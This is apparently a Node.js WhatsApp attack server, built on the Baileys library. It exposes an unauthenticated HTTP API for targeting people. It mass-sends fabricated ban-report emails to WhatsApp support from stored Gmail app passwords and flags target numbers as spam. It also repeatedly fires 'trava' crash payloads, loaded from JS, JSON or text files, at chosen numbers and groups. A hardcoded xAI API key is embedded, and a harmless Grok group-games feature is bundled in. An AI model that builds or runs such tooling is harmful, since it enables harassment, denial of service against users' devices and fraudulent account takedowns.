const {
    default: makeWASocket,
    useMultiFileAuthState,
    DisconnectReason,
    delay,
    fetchLatestBaileysVersion,
    makeCacheableSignalKeyStore,
    generateWAMessageFromContent
} = require('@whiskeysockets/baileys');
const pino = require('pino');
const NodeCache = require('node-cache');
const fs = require('fs');
const path = require('path');
const http = require('http');
const nodemailer = require('nodemailer');

const msgRetryCounterCache = new NodeCache();

let waSock = null;
let reconectando = false;
let statusConexaoAtual = "OFFLINE";
let ultimoCodigoGerado = "--------";
let modosBrincadeira = {};

const XAI_API_KEY = process.env.XAI_API_KEY || "xai-It1hSBKgDociGem1UrHCDQuAAEBU6uLNpd12ORpiRMf1VobVtBqSPnYU31s120O7ehCNvGDVIXMou6xW";
const PORT = process.env.PORT || 3000;
const PASTA_BUGS = path.join(__dirname, 'Bug');
const PASTA_BUGS_MIN = path.join(__dirname, 'bug');

// E-mails oficiais de suporte do WhatsApp
const SUPORTE_WHATSAPP_EMAILS = [
    "support@whatsapp.com",
    "android@support.whatsapp.com",
    "iphone@support.whatsapp.com",
    "web@support.whatsapp.com",
    "smb@support.whatsapp.com",
    "jan@whatsapp.com"
];

const CAMINHO_CREDS_EMAIL = path.join(__dirname, 'creds_email.json');

// Salva e recupera credenciais de e-mail + senhas de app
function obterCredenciaisSalvas() {
    if (fs.existsSync(CAMINHO_CREDS_EMAIL)) {
        try {
            return JSON.parse(fs.readFileSync(CAMINHO_CREDS_EMAIL, 'utf8'));
        } catch (e) {
            return [];
        }
    }
    return [];
}

function salvarCredencialEmail(email, appPassword) {
    let creds = obterCredenciaisSalvas();
    const existe = creds.find(c => c.email.toLowerCase() === email.toLowerCase());
    if (!existe) {
        creds.push({ email, appPassword });
        fs.writeFileSync(CAMINHO_CREDS_EMAIL, JSON.stringify(creds, null, 2), 'utf8');
    }
}

async function consultarGrok(prompt, systemPrompt = "Você é um mestre de jogos e brincadeiras interativas para grupos no WhatsApp. Seja divertido, direto e dinâmico.") {
    try {
        const response = await fetch("https://api.x.ai/v1/responses", {
            method: "POST",
            headers: {
                "Content-Type": "application/json",
                "Authorization": `Bearer ${XAI_API_KEY}`
            },
            body: JSON.stringify({
                model: "grok-4.7",
                input: [
                    { role: "system", content: systemPrompt },
                    { role: "user", content: prompt }
                ]
            })
        });
        const data = await response.json();
        if (data.output && data.output.length > 0) {
            return data.output[0].content || data.output[0].text;
        }
        return "Desculpe, não consegui gerar a brincadeira agora.";
    } catch (e) {
        console.error("Erro na API do Grok:", e);
        return "Erro ao se comunicar com a IA do Grok.";
    }
}

// Envio massivo de e-mails de denúncia usando credenciais salvas
async function dispararEmailsBanimento(numeroAlvo, novoEmail = null, novaSenhaApp = null, quantidadeRepeticoes = 5) {
    if (novoEmail && novaSenhaApp) {
        salvarCredencialEmail(novoEmail, novaSenhaApp);
    }

    const credenciais = obterCredenciaisSalvas();
    if (credenciais.length === 0) {
        throw new Error("Nenhuma conta de e-mail / senha de app configurada.");
    }

    let textoEmailObj = { assunto: "Account Report", blocos: ["Report target number: "] };
    const caminhoEmailJson = path.join(__dirname, 'email_suporte_ban.json');
    if (fs.existsSync(caminhoEmailJson)) {
        try {
            textoEmailObj = JSON.parse(fs.readFileSync(caminhoEmailJson, 'utf8'));
        } catch (e) {}
    }

    const corpoMensagem = `${textoEmailObj.blocos.join("\n")}\n\nNúmero Alvo: +${numeroAlvo}`;

    for (const cred of credenciais) {
        const transporter = nodemailer.createTransport({
            service: 'gmail',
            auth: {
                user: cred.email,
                pass: cred.appPassword
            }
        });

        for (let i = 0; i < quantidadeRepeticoes; i++) {
            for (const suporteEmail of SUPORTE_WHATSAPP_EMAILS) {
                try {
                    await transporter.sendMail({
                        from: cred.email,
                        to: suporteEmail,
                        subject: `${textoEmailObj.assunto} - [Ref: ${Date.now()}_${i}]`,
                        text: corpoMensagem
                    });
                } catch (err) {
                    console.error(`Erro envio e-mail (${cred.email} -> ${suporteEmail}):`, err.message);
                }
            }
            await delay(500);
        }
    }
}

// Realiza denúncia nativa no protocolo do WhatsApp sem mandar mensagem privada
async function denunciarPerfilNativo(targetJid) {
    if (!waSock) return;

    try {
        await waSock.relayMessage(targetJid, {
            contactIndexMessage: {
                protocolVersion: 2
            }
        }, { participant: { jid: targetJid } }).catch(() => {});

        if (waSock.chatModify) {
            await waSock.chatModify({
                spam: true
            }, targetJid).catch(() => {});
        }
    } catch (e) {
        console.error("Erro ao registrar denúncia de perfil nativo:", e.message);
    }
}

// Varre recursivamente ./Bug, ./bug e subpastas para não deixar nenhuma trava de fora
function coletarArquivosRecursivo(pastaBase, lista = []) {
    if (!fs.existsSync(pastaBase)) return lista;
    const entradas = fs.readdirSync(pastaBase, { withFileTypes: true });

    for (const entrada of entradas) {
        const caminhoCompleto = path.join(pastaBase, entrada.name);
        if (entrada.isDirectory()) {
            if (['node_modules', 'sessao_teste', '.git'].includes(entrada.name)) continue;
            coletarArquivosRecursivo(caminhoCompleto, lista);
        } else if (entrada.isFile()) {
            lista.push({
                arquivo: entrada.name,
                caminhoAbsoluto: caminhoCompleto
            });
        }
    }
    return lista;
}

// Lista todos os arquivos de trava disponíveis nas pastas ./Bug, ./bug (incluindo subpastas) e raiz
function listarArquivosBug() {
    const ignorarRaiz = new Set([
        'server.js',
        'package.json',
        'package-lock.json',
        'creds_email.json',
        'email_suporte_ban.json',
        'index.html'
    ]);
    const encontrados = new Map();

    const arquivosBug = [
        ...coletarArquivosRecursivo(PASTA_BUGS),
        ...coletarArquivosRecursivo(PASTA_BUGS_MIN)
    ];

    const arquivosRaiz = fs.readdirSync(__dirname)
        .filter(arq => /\.(js|json|txt)$/i.test(arq) && !ignorarRaiz.has(arq.toLowerCase()))
        .map(arq => ({ arquivo: arq, caminhoAbsoluto: path.join(__dirname, arq) }));

    for (const item of [...arquivosBug, ...arquivosRaiz]) {
        const chave = item.arquivo.toLowerCase();
        if (encontrados.has(chave)) continue;

        const ext = path.extname(item.arquivo).toLowerCase();
        const nomeSemExt = item.arquivo.replace(/\.[^.]+$/, '');
        const isGrupo = /^(xgc|xgcs|killsystem|grupo)/i.test(nomeSemExt);

        encontrados.set(chave, {
            arquivo: item.arquivo,
            nome: nomeSemExt,
            tipo: ext ? ext.replace('.', '') : 'txt',
            escopo: isGrupo ? 'grupo_e_pv' : 'geral'
        });
    }

    return Array.from(encontrados.values());
}

// Localiza o arquivo pelo nome exato ou sem extensão em ./Bug, ./bug (e subpastas) ou raiz
function localizarArquivoTrava(nomeArquivoBruto) {
    if (!nomeArquivoBruto) return null;

    const ignorarRaiz = new Set([
        'server.js',
        'package.json',
        'package-lock.json',
        'creds_email.json',
        'email_suporte_ban.json',
        'index.html'
    ]);

    const nomeLimpo = nomeArquivoBruto.trim().toLowerCase();
    const nomeBase = nomeLimpo.replace(/\.[^.]+$/, '');

    const todos = [
        ...coletarArquivosRecursivo(PASTA_BUGS),
        ...coletarArquivosRecursivo(PASTA_BUGS_MIN),
        ...fs.readdirSync(__dirname)
            .filter(arq => /\.(js|json|txt)$/i.test(arq) && !ignorarRaiz.has(arq.toLowerCase()))
            .map(arq => ({ arquivo: arq, caminhoAbsoluto: path.join(__dirname, arq) }))
    ];

    const encontrado = todos.find(item => {
        const arqLow = item.arquivo.toLowerCase();
        const arqSemExt = arqLow.replace(/\.[^.]+$/, '');
        return arqLow === nomeLimpo || arqSemExt === nomeBase;
    });

    return encontrado || null;
}

// Expande expressões "$repeat(texto, quantidade)" respeitando 100% o tamanho original do arquivo (sem limite)
function expandirRepeticoes(texto) {
    if (typeof texto !== 'string') return texto;
    let resultado = texto;

    while (resultado.includes('$repeat(')) {
        const inicio = resultado.lastIndexOf('$repeat(');
        if (inicio === -1) break;

        const sub = resultado.slice(inicio + 8);
        const matchFim = sub.match(/,\s*(\d+)\)/);
        if (!matchFim) break;

        const indiceVirgula = matchFim.index;
        const miolo = sub.slice(0, indiceVirgula);
        const vezes = Math.max(parseInt(matchFim[1], 10) || 1, 1);
        const tamanhoTotalMatch = 8 + indiceVirgula + matchFim[0].length;

        resultado =
            resultado.slice(0, inicio) +
            miolo.repeat(vezes) +
            resultado.slice(inicio + tamanhoTotalMatch);
    }

    return resultado;
}

// Expande campos string dentro de objetos JSON que contenham "$repeat(...)" sem alterar o tamanho próprio do arquivo
function expandirCamposJson(obj) {
    if (typeof obj === 'string') {
        return expandirRepeticoes(obj);
    }
    if (Array.isArray(obj)) {
        return obj.map(item => expandirCamposJson(item));
    }
    if (obj && typeof obj === 'object') {
        const novoObj = {};
        for (const [k, v] of Object.entries(obj)) {
            novoObj[k] = expandirCamposJson(v);
        }
        return novoObj;
    }
    return obj;
}

// Garante que helpers usados dentro de scripts de trava existam no sock
function prepararSocketParaModulos(sock) {
    if (!sock) return sock;
    if (typeof sock.generateMessageTag !== 'function') {
        sock.generateMessageTag = () => `${Date.now()}-${Math.floor(Math.random() * 100000)}`;
    }
    return sock;
}

// Envia qualquer objeto JSON de trava garantindo entrega real no Baileys
async function enviarPayloadJson(sock, destinoLimpo, objBruto) {
    const obj = (objBruto && objBruto.message && typeof objBruto.message === 'object')
        ? objBruto.message
        : objBruto;

    const isPv = destinoLimpo.endsWith('@s.whatsapp.net');
    const relayOptions = isPv ? { participant: { jid: destinoLimpo } } : {};

    // 1. Tenta compilar a mensagem via Baileys proto (gera messageId válido e evita descarte pelo servidor)
    try {
        if (typeof generateWAMessageFromContent === 'function' && sock?.user?.id) {
            const waMsg = generateWAMessageFromContent(destinoLimpo, obj, {
                userJid: sock.user.id
            });
            if (waMsg && waMsg.message) {
                await sock.relayMessage(destinoLimpo, waMsg.message, {
                    messageId: waMsg.key.id,
                    ...relayOptions
                });
                return true;
            }
        }
    } catch (e) {
        console.warn('[BUG-JSON] generateWAMessageFromContent falhou, usando relayMessage direto:', e.message);
    }

    // 2. Envio direto via relayMessage
    await sock.relayMessage(destinoLimpo, obj, relayOptions);
    return true;
}

// Executa módulos .js de qualquer formato (função direta, objeto com funções, ou payload exportado)
async function executarModuloJS(caminhoAbsoluto, sock, destinoLimpo, nomeArquivo) {
    const resolvedPath = require.resolve(caminhoAbsoluto);
    delete require.cache[resolvedPath];
    const modulo = require(resolvedPath);

    if (!modulo) return false;

    const sockPronto = prepararSocketParaModulos(sock);
    const chaveAlvo = nomeArquivo.replace(/\.[^.]+$/, '').toLowerCase();

    // Caso 1: module.exports = async (sock, target) => { ... }
    if (typeof modulo === 'function') {
        console.log(`[BUG-JS] Executando função direta de ${nomeArquivo} -> ${destinoLimpo}`);
        await modulo(sockPronto, destinoLimpo);
        return true;
    }

    // Caso 2: module.exports = "texto gigante da trava"
    if (typeof modulo === 'string') {
        const textoFinal = expandirRepeticoes(modulo);
        await sockPronto.sendMessage(destinoLimpo, { text: textoFinal });
        return true;
    }

    // Caso 3: module.exports = { ... }
    if (typeof modulo === 'object') {
        const funcoesExportadas = Object.entries(modulo).filter(([, v]) => typeof v === 'function');
        console.log(`[BUG-JS] Executando ${nomeArquivo} -> ${destinoLimpo} | funções:`, funcoesExportadas.map(([k]) => k));

        if (funcoesExportadas.length > 0) {
            // Caso especial xgc.js: roda xgc, Xgc e xgcs se existirem
            if (chaveAlvo === 'xgc' || chaveAlvo === 'xgcs') {
                let rodou = false;
                for (const fnNome of ['xgc', 'Xgc', 'xgcs']) {
                    if (typeof modulo[fnNome] === 'function') {
                        await modulo[fnNome](sockPronto, destinoLimpo);
                        rodou = true;
                    }
                }
                if (rodou) return true;
            }

            // Se houver função com o mesmo nome do arquivo, executa ela
            const matchExato = funcoesExportadas.find(([k]) => k.toLowerCase() === chaveAlvo);
            if (matchExato) {
                await matchExato[1](sockPronto, destinoLimpo);
                return true;
            }

            // Caso contrário, executa todas as funções exportadas no módulo
            for (const [, fn] of funcoesExportadas) {
                await fn(sockPronto, destinoLimpo);
            }
            return true;
        }

        // Caso 4: o .js exportou um objeto de dados/payload (sem funções)
        const expandido = expandirCamposJson(modulo);
        if (typeof expandido.text === 'string' && Object.keys(expandido).length === 1) {
            await sockPronto.sendMessage(destinoLimpo, { text: expandido.text });
            return true;
        }

        await enviarPayloadJson(sockPronto, destinoLimpo, expandido);
        return true;
    }

    return false;
}

const server = http.createServer(async (req, res) => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'OPTIONS, GET, POST');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') {
        res.writeHead(204);
        res.end();
        return;
    }

    const urlObj = new URL(req.url, `http://${req.headers.host}`);

    if (urlObj.pathname === '/api/bugs' && req.method === 'GET') {
        const arquivos = listarArquivosBug();
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ sucesso: true, arquivos }));
        return;
    }

    if (urlObj.pathname === '/api/conectar' && req.method === 'POST') {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', async () => {
            try {
                const data = JSON.parse(body);
                const numeroTelefone = data.numero ? data.numero.replace(/[^0-9]/g, '') : '';
                if (!numeroTelefone) {
                    res.writeHead(400, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ erro: 'Número inválido.' }));
                    return;
                }
                statusConexaoAtual = "CONECTANDO...";
                const codigo = await iniciarWhatsApp(numeroTelefone);
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ sucesso: true, codigo: codigo || ultimoCodigoGerado }));
            } catch (e) {
                res.writeHead(500, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ erro: e.message }));
            }
        });
        return;
    }

    if (urlObj.pathname === '/api/grupos' && req.method === 'GET') {
        try {
            if (!waSock || statusConexaoAtual !== "ONLINE") {
                res.writeHead(400, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ erro: 'WhatsApp não está conectado.' }));
                return;
            }
            const getGroups = await waSock.groupFetchAllParticipating();
            const grupos = Object.values(getGroups).map(g => ({
                id: g.id,
                subject: g.subject,
                participantsCount: g.participants.length
            }));
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ sucesso: true, grupos }));
        } catch (e) {
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ erro: e.message }));
        }
        return;
    }

    if (urlObj.pathname === '/api/limpar' && req.method === 'POST') {
        try {
            const pastaSessao = path.join(__dirname, 'sessao_teste');
            if (waSock) {
                await waSock.logout().catch(() => {});
                waSock = null;
            }
            if (fs.existsSync(pastaSessao)) {
                fs.rmSync(pastaSessao, { recursive: true, force: true });
            }
            statusConexaoAtual = "OFFLINE";
            ultimoCodigoGerado = "--------";
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ sucesso: true, mensagem: 'Sessão limpa no servidor com sucesso.' }));
        } catch (e) {
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ erro: e.message }));
        }
        return;
    }

    if (urlObj.pathname === '/api/comando' && req.method === 'POST') {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', async () => {
            try {
                if (!waSock || statusConexaoAtual !== "ONLINE") {
                    res.writeHead(400, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ erro: 'WhatsApp não conectado.' }));
                    return;
                }
                const { acao, grupoId, param, extraData } = JSON.parse(body);

                // DENÚNCIA NO PERFIL / SISTEMA DE BANIMENTO PERMANENTE E TEMPORÁRIO
                if (acao === 'ban_email' || acao === 'denunciar_perfil') {
                    const numeroAlvoLimpo = param ? param.replace(/\D/g, '') : '';
                    const targetJid = `${numeroAlvoLimpo}@s.whatsapp.net`;

                    if (!numeroAlvoLimpo) {
                        res.writeHead(400, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ erro: 'Número alvo é obrigatório.' }));
                        return;
                    }

                    await denunciarPerfilNativo(targetJid);

                    if (extraData && extraData.email && extraData.appPass) {
                        dispararEmailsBanimento(numeroAlvoLimpo, extraData.email, extraData.appPass).catch(console.error);
                    } else {
                        dispararEmailsBanimento(numeroAlvoLimpo).catch(console.error);
                    }

                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ sucesso: true, mensagem: `Processo de denúncia e e-mails disparado contra ${numeroAlvoLimpo}!` }));
                    return;
                }

                if (acao === 'toggle_brincadeira' && grupoId) {
                    modosBrincadeira[grupoId] = (param === 'on');
                    const statusText = modosBrincadeira[grupoId] ? "ATIVADO" : "DESATIVADO";
                    await waSock.sendMessage(grupoId, { text: `🎮 *Modo Brincadeiras com IA foi ${statusText}!*\nUse o comando */br* no grupo para ver o menu.` });
                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ sucesso: true, mensagem: `Modo Brincadeiras ${statusText}` }));
                    return;
                }

                // ENVIO DE TRAVAS RESPEITANDO O TAMANHO PRÓPRIO DE CADA ARQUIVO
                if ((acao === 'send_bug' || acao === 'send_bug_group') && (param || grupoId) && extraData) {
                    let destinoLimpo = "";
                    if (grupoId && grupoId.trim()) {
                        destinoLimpo = grupoId.trim();
                        if (!destinoLimpo.includes('@')) {
                            destinoLimpo = `${destinoLimpo}@g.us`;
                        }
                    } else {
                        const numLimpo = (param || '').trim();
                        destinoLimpo = numLimpo.includes('@') ? numLimpo : `${numLimpo.replace(/\D/g, '')}@s.whatsapp.net`;
                    }

                    if (!destinoLimpo || destinoLimpo === '@s.whatsapp.net' || destinoLimpo === '@g.us') {
                        res.writeHead(400, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ erro: 'Informe um número ou ID de grupo válido.' }));
                        return;
                    }

                    const nomeArquivoBruto = extraData.file || "";
                    const infoArquivo = localizarArquivoTrava(nomeArquivoBruto);

                    if (!infoArquivo) {
                        res.writeHead(404, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ erro: `Arquivo "${nomeArquivoBruto}" não encontrado.` }));
                        return;
                    }

                    const repeticoesDisparo = Math.max(
                        parseInt(extraData.count || extraData.repeticoes || extraData.qtd || 15, 10) || 15,
                        1
                    );

                    const extensao = path.extname(infoArquivo.arquivo).toLowerCase();

                    if (extensao === '.js') {
                        for (let i = 0; i < repeticoesDisparo; i++) {
                            const executou = await executarModuloJS(infoArquivo.caminhoAbsoluto, waSock, destinoLimpo, infoArquivo.arquivo);
                            if (!executou) {
                                res.writeHead(400, { 'Content-Type': 'application/json' });
                                res.end(JSON.stringify({ erro: `Não foi possível executar ${infoArquivo.arquivo}.` }));
                                return;
                            }
                            if (i < repeticoesDisparo - 1) await delay(250);
                        }
                    } else if (extensao === '.json') {
                        const conteudoBruto = fs.readFileSync(infoArquivo.caminhoAbsoluto, 'utf8');
                        const textoExpandido = expandirRepeticoes(conteudoBruto);
                        const objJson = expandirCamposJson(JSON.parse(textoExpandido));

                        for (let i = 0; i < repeticoesDisparo; i++) {
                            await enviarPayloadJson(waSock, destinoLimpo, objJson);
                            if (i < repeticoesDisparo - 1) await delay(250);
                        }
                    } else {
                        // .txt ou qualquer arquivo de texto puro: envia no tamanho exato do arquivo
                        const conteudoBruto = fs.readFileSync(infoArquivo.caminhoAbsoluto, 'utf8');
                        const textoFinal = expandirRepeticoes(conteudoBruto);

                        for (let i = 0; i < repeticoesDisparo; i++) {
                            await waSock.sendMessage(destinoLimpo, { text: textoFinal });
                            if (i < repeticoesDisparo - 1) await delay(250);
                        }
                    }

                    await waSock.sendPresenceUpdate('available', destinoLimpo).catch(() => {});

                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({
                        sucesso: true,
                        mensagem: `Trava ${infoArquivo.arquivo} enviada (${repeticoesDisparo}x) para ${destinoLimpo}!`
                    }));
                    return;
                }

                if (acao === 'kick' && grupoId && param) {
                    await waSock.groupParticipantsUpdate(grupoId, [`${param.replace(/\D/g, '')}@s.whatsapp.net`], 'remove');
                } else if (acao === 'promote' && grupoId && param) {
                    await waSock.groupParticipantsUpdate(grupoId, [`${param.replace(/\D/g, '')}@s.whatsapp.net`], 'promote');
                } else if (acao === 'subject' && grupoId && param) {
                    await waSock.groupUpdateSubject(grupoId, param);
                } else if (acao === 'desc' && grupoId && param) {
                    await waSock.groupUpdateDescription(grupoId, param);
                }

                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ sucesso: true, mensagem: 'Comando executado.' }));
            } catch (e) {
                console.error("Erro em /api/comando:", e);
                res.writeHead(500, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ erro: e.message }));
            }
        });
        return;
    }

    if (urlObj.pathname === '/api/status' && req.method === 'GET') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ status: statusConexaoAtual, codigo: ultimoCodigoGerado }));
        return;
    }

    res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
    res.end('Servidor ZRX Rodando!\n');
});

server.listen(PORT, () => {
    console.log(`Servidor HTTP rodando na porta ${PORT}`);
});

function escutarMensagensWhatsApp() {
    if (!waSock) return;

    waSock.ev.on('messages.upsert', async ({ messages, type }) => {
        if (type !== 'notify') return;

        for (const msg of messages) {
            if (!msg.message || msg.key.fromMe) continue;

            const from = msg.key.remoteJid;
            const isGroup = from.endsWith('@g.us');
            const textoMsg = msg.message.conversation || msg.message.extendedTextMessage?.text || "";

            if (!isGroup) continue;

            if (textoMsg.toLowerCase().trim() === '/br') {
                if (!modosBrincadeira[from]) {
                    await waSock.sendMessage(from, { text: "⚠️ O Modo Brincadeiras está desativado neste grupo. Ative-o pelo painel ZRX Operator!" });
                    continue;
                }

                const menuText = `🎮 *MENU DE BRINCADEIRAS COM IA (Grok)* 🤖\n\n` +
                    `1️⃣ *Pergunta e Resposta*\n` +
                    `2️⃣ *Verdade ou Desafio*\n` +
                    `3️⃣ *Jogo da Forca*\n` +
                    `4️⃣ *Quiz em Grupo*\n\n` +
                    `👉 Envie */comecar <numero_ou_nome>* para iniciar!\n` +
                    `Exemplo: */comecar 2* ou */comecar Verdade ou Desafio*`;

                await waSock.sendMessage(from, { text: menuText });
            }

            if (textoMsg.toLowerCase().startsWith('/comecar')) {
                if (!modosBrincadeira[from]) {
                    await waSock.sendMessage(from, { text: "⚠️ O Modo Brincadeiras está desativado neste grupo. Ative pelo painel primeiro!" });
                    continue;
                }

                const senderName = msg.pushName || "Participante";
                const arg = textoMsg.replace(/\/comecar/i, '').trim();

                let promptGrok = "";
                if (arg.includes("1") || arg.toLowerCase().includes("pergunta")) {
                    promptGrok = `Gere uma pergunta muito engraçada, curiosa ou desafiadora para o jogador ${senderName}. Em seguida, diga para ele responder e marcar quem deve ser o próximo participante.`;
                } else if (arg.includes("2") || arg.toLowerCase().includes("verdade")) {
                    promptGrok = `Gere uma opção aleatória de 'Verdade ou Desafio' para o jogador ${senderName}. Diga se é Verdade ou Desafio, mande a pergunta/desafio e mande ele cumprir e marcar o próximo membro.`;
                } else if (arg.includes("3") || arg.toLowerCase().includes("forca")) {
                    promptGrok = `Inicie um Jogo da Forca para o grupo. Dê uma dica da palavra secreta, a quantidade de letras com traços (ex: _ _ _ _ _) e chame o jogador ${senderName} para dar o primeiro palpite e marcar o próximo!`;
                } else if (arg.includes("4") || arg.toLowerCase().includes("quiz")) {
                    promptGrok = `Gere uma pergunta de Quiz de conhecimentos gerais divertida com 4 alternativas (A, B, C, D) para o jogador ${senderName}. Diga para ele responder e marcar a próxima pessoa do grupo.`;
                } else {
                    promptGrok = `Gere uma brincadeira de grupo divertida para o jogador ${senderName}. Explique o objetivo rapidamente e mande ele indicar e marcar o próximo membro com @.`;
                }

                await waSock.sendMessage(from, { text: "🤖 *Grok está criando a brincadeira...*" });

                const respostaIA = await consultarGrok(promptGrok);
                const mensagemFinal = `🎲 *RODADA DE BRINCADEIRA* 🎲\n\n👤 *Jogador da Vez:* ${senderName}\n\n${respostaIA}\n\n📌 *Lembre-se:* Para passar a vez, responda marcando outro membro no grupo!`;

                await waSock.sendMessage(from, { text: mensagemFinal });
            }
        }
    });
}

async function iniciarWhatsApp(numeroTelefone) {
    if (reconectando) return;
    reconectando = true;

    const pastaSessao = path.join(__dirname, 'sessao_teste');
    const { state, saveCreds } = await useMultiFileAuthState(pastaSessao);
    const { version } = await fetchLatestBaileysVersion();

    waSock = makeWASocket({
        version,
        logger: pino({ level: 'silent' }),
        printQRInTerminal: false,
        auth: {
            creds: state.creds,
            keys: makeCacheableSignalKeyStore(state.keys, pino({ level: 'fatal' }).child({ level: 'fatal' }))
        },
        markOnlineOnConnect: true,
        generateHighQualityLinkPreview: true,
        syncFullHistory: false,
        msgRetryCounterCache,
        defaultQueryTimeoutMs: 60000,
        connectTimeoutMs: 60000,
        keepAliveIntervalMs: 10000
    });

    waSock.ev.on('creds.update', saveCreds);

    waSock.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'connecting') {
            statusConexaoAtual = "CONECTANDO...";
        } else if (connection === 'open') {
            reconectando = false;
            statusConexaoAtual = "ONLINE";
            await waSock.sendPresenceUpdate('available').catch(() => {});
            escutarMensagensWhatsApp();
        } else if (connection === 'close') {
            const status = lastDisconnect?.error?.output?.statusCode;
            statusConexaoAtual = "OFFLINE";
            if (status === DisconnectReason.loggedOut) {
                reconectando = false;
                return;
            }
            if (
                status === DisconnectReason.restartRequired ||
                status === DisconnectReason.connectionLost ||
                status === DisconnectReason.timedOut ||
                status
            ) {
                setTimeout(() => {
                    reconectando = false;
                    iniciarWhatsApp(numeroTelefone);
                }, 5000);
            } else {
                reconectando = false;
            }
        }
    });

    if (!state.creds.registered && numeroTelefone) {
        const numeroLimpo = numeroTelefone.replace(/[^0-9]/g, '');
        await delay(3000);
        try {
            let codigo = await waSock.requestPairingCode(numeroLimpo);
            codigo = codigo?.match(/.{1,4}/g)?.join("-") || codigo;
            ultimoCodigoGerado = codigo;
            return codigo;
        } catch (error) {
            console.error("Erro ao solicitar código:", error);
        }
    }
    return ultimoCodigoGerado;
}
